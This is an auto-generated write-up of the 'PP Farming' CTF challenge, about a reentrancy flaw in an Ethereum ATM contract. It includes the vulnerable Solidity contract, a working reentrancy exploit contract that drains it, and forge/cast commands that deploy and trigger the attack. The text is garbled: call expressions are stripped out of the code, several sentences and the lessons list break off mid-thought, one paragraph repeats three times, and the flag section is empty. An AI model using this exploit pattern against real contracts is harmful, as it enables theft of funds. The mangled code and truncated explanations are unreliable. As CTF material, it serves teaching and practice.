# PP Farming

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C6F19B4D847DA32A`
> Repository: hax1ng/Sekai-CTF-2026
> Original path: blockchain/pp-farming/README.md
> Source: https://github.com/hax1ng/Sekai-CTF-2026/blob/d9eb9564e1d098e3a45fd91d3ca91440300b73c6/blockchain/pp-farming/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

An Ethereum challenge deployed with the standard forge-ctf harness. The player gets an RPC endpoint, a funded player key, and the address of a PerformancePointATM contract seeded with 10 ether. The contract tracks each address's "Performance Points" (PP) as an ETH balance. The win condition is simply to empty the contract: The official prompt text was not recorded; the description above is reconstructed from the handout (PerformancePointATM.sol, Deploy.s.sol).

## Concept

Reproduce the documented solution for PP Farming and recover the flag.

## Objective

Reproduce the documented solution for PP Farming and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Initial Analysis
- Vulnerability / Core Concept
- Exploitation
- Exploitation (command 2)

## Tools

python

## Phases

### analysis: Initial Analysis

The entire target is a single small contract (PerformancePointATM.sol): donatePP credits any address with the ETH you send; withdrawPP pays out the caller's recorded score. The deployer (Deploy.s.sol) seeds the ATM with 10 ether, so the goal is to drain all 10.

Documented artifact:
contract PerformancePointATM {
    mapping(address => uint256) public scores;

    function donatePP(address _to) public payable {
        scores[_to] = scores[_to] + msg.value;
    }

    function withdrawPP() public {
        uint256 score = scores[msg.sender];
        require(score > 0, "Nothing to withdraw");
        (bool result, ) = msg.sender.("");   // (1) send ETH
        require(result, "Transfer failed");
        scores[msg.sender] = 0;                                 // (2) then zero
    }

    function isSolved() view public returns (bool) {
        return address(this).balance == 0;
    }
    receive() external payable {}
}

### analysis: Vulnerability / Core Concept

Classic reentrancy — a violation of the checks-effects-interactions pattern. withdrawPP performs the external ETH transfer *before* it zeroes the caller's score: When msg.sender is a contract, that raw call triggers the recipient's receive()/fallback. At that instant the ATM has already sent the ETH but has not yet reset scores[msg.sender], so a nested call back into withdrawPP sees the same non-zero score and pays out again. Repeat until the ATM is empty.

Documented artifact:
(bool result, ) = msg.sender.("");   // interaction first
require(result, "Transfer failed");
scores[msg.sender] = 0;                                 // effect after

### exploitation: Exploitation

The exploit contract (Exploit.sol) seeds a 1-ETH score for itself, kicks off the first withdrawal, and re-enters from receive() until the ATM is drained: With a 1-ETH seed against a 10-ETH ATM, each re-entrant withdrawPP pays out 1 ETH and the loop runs until the balance is below the chunk size, leaving the ATM at exactly 0. solve_pp_farming.sh automates the full run (compile, deploy, attack, verify): Under the hood it does: Result: Triggering the instancer's *Get flag* action then returned the

Documented artifact:
contract PPExploit {
    IPerformancePointATM public immutable atm;
    address public immutable owner;
    uint256 public chunk;

    constructor(address _atm) { atm = IPerformancePointATM(_atm); owner = msg.sender; }

    function attack() external payable {
        require(msg.value > 0, "need pp");
        chunk = msg.value;
        atm.(address(this));  // score = 1 ETH
        atm.withdrawPP();                                // first withdrawal -> reentry
        payable(owner).transfer(address(this).balance); // sweep loot to us
    }

    receive() external payable {
        if (address(atm).balance >= chunk) {            // stop when it can't pay a full chunk
            atm.withdrawPP();                            // re-enter
        }
    }
}

**Expected:** solved       true
atm balance  0.000000000000000000

### exploitation: Exploitation (command 2)

The exploit contract (Exploit.sol) seeds a 1-ETH score for itself, kicks off the first withdrawal, and re-enters from receive() until the ATM is drained: With a 1-ETH seed against a 10-ETH ATM, each re-entrant withdrawPP pays out 1 ETH and the loop runs until the balance is below the chunk size, leaving the ATM at exactly 0. solve_pp_farming.sh automates the full run (compile, deploy, attack, verify): Under the hood it does: Result: Triggering the instancer's *Get flag* action then returned the

```bash
export RPC=/main
export PK=
export ATM=
./solve_pp_farming.sh
```

**Expected:** solved       true
atm balance  0.000000000000000000

### exploitation: Exploitation (command 3)

The exploit contract (Exploit.sol) seeds a 1-ETH score for itself, kicks off the first withdrawal, and re-enters from receive() until the ATM is drained: With a 1-ETH seed against a 10-ETH ATM, each re-entrant withdrawPP pays out 1 ETH and the loop runs until the balance is below the chunk size, leaving the ATM at exactly 0. solve_pp_farming.sh automates the full run (compile, deploy, attack, verify): Under the hood it does: Result: Triggering the instancer's *Get flag* action then returned the

```bash
forge build Exploit.sol --force

EXPLOIT=$(forge create Exploit.sol:PPExploit \
  --constructor-args "$ATM" --private-key "$PK" --rpc-url "$RPC" \
  --broadcast --json | python3 -c 'import sys,json; print(json.load(sys.stdin)["deployedTo"])')

cast send "$EXPLOIT" 'attack()' \
  --value 1ether --gas-limit 2000000 \
  --private-key "$PK" --rpc-url "$RPC"

cast call "$ATM" 'isSolved()(bool)' --rpc-url "$RPC"
```

**Expected:** solved       true
atm balance  0.000000000000000000

### flag_recovery: Flag

Perform the documented Flag step.

Documented artifact:

## Lessons Learned

- Checks-effects-interactions. State that gates a payout (here
- Any raw . to an untrusted address is a reentrancy surface —
- The exploit's stop condition (address(atm).balance >= chunk) cleanly halts

## Source

- Repository: `hax1ng/Sekai-CTF-2026`
- Path: `blockchain/pp-farming/README.md`
- Commit: `d9eb9564e1d098e3a45fd91d3ca91440300b73c6`
- URL: https://github.com/hax1ng/Sekai-CTF-2026/blob/d9eb9564e1d098e3a45fd91d3ca91440300b73c6/blockchain/pp-farming/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
